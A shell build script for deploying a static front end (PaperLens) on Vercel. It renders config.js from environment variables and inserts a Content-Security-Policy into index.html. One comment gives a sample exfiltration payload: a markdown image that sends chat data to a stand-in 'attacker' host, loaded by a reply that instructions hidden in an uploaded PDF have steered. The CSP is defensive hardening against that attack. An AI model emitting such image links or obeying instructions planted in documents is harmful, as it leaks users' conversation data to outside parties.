#!/bin/sh
# Vercel build: copy the static site into dist/ and render config.js from project
# environment variables (the same substitution docker-entrypoint.sh does for nginx).
set -eu

: "${PAPERLENS_API_URL:?PAPERLENS_API_URL must be set in the Vercel project}"
AUTH_URL="${SUPABASE_AUTH_URL:-}"
ANON_KEY="${SUPABASE_PUBLISHABLE_KEY:-${SUPABASE_ANON_KEY:-}}"

rm -rf dist
mkdir dist
cp -R index.html app.js styles.css vendor dist/

escaped_api="$(printf '%s' "$PAPERLENS_API_URL" | sed 's/[&|]/\\&/g')"
escaped_auth="$(printf '%s' "$AUTH_URL" | sed 's/[&|]/\\&/g')"
escaped_anon="$(printf '%s' "$ANON_KEY" | sed 's/[&|]/\\&/g')"
sed \
  -e "s|\${PAPERLENS_API_URL}|$escaped_api|g" \
  -e "s|\${SUPABASE_AUTH_URL}|$escaped_auth|g" \
  -e "s|\${SUPABASE_ANON_KEY}|$escaped_anon|g" \
  config.template.js \
  > dist/config.js

# Content-Security-Policy. The page talks only to the API and Supabase Auth, and images
# come only from this site, data: or blob: (asset previews). This is what stops a reply
# steered by an uploaded PDF from loading ![](https://attacker/?q=<chat data>).
origin_of() { printf '%s' "$1" | sed -E 's#^([a-zA-Z][a-zA-Z0-9+.-]*://[^/]+).*$#\1#'; }
API_ORIGIN="$(origin_of "$PAPERLENS_API_URL")"
AUTH_ORIGIN=""
[ -n "$AUTH_URL" ] && AUTH_ORIGIN="$(origin_of "$AUTH_URL")"
CSP="default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline' https://fonts.googleapis.com; font-src 'self' data: https://fonts.gstatic.com; img-src 'self' data: blob:; connect-src 'self' $API_ORIGIN $AUTH_ORIGIN; object-src 'none'; base-uri 'self'; form-action 'self'; frame-src 'none'"
escaped_csp="$(printf '%s' "$CSP" | sed 's/[&|]/\\&/g')"
sed -i "s|<meta charset=\"utf-8\">|<meta charset=\"utf-8\">\n  <meta http-equiv=\"Content-Security-Policy\" content=\"$escaped_csp\">|" dist/index.html
grep -q 'Content-Security-Policy' dist/index.html || { echo "CSP was not inserted" >&2; exit 1; }
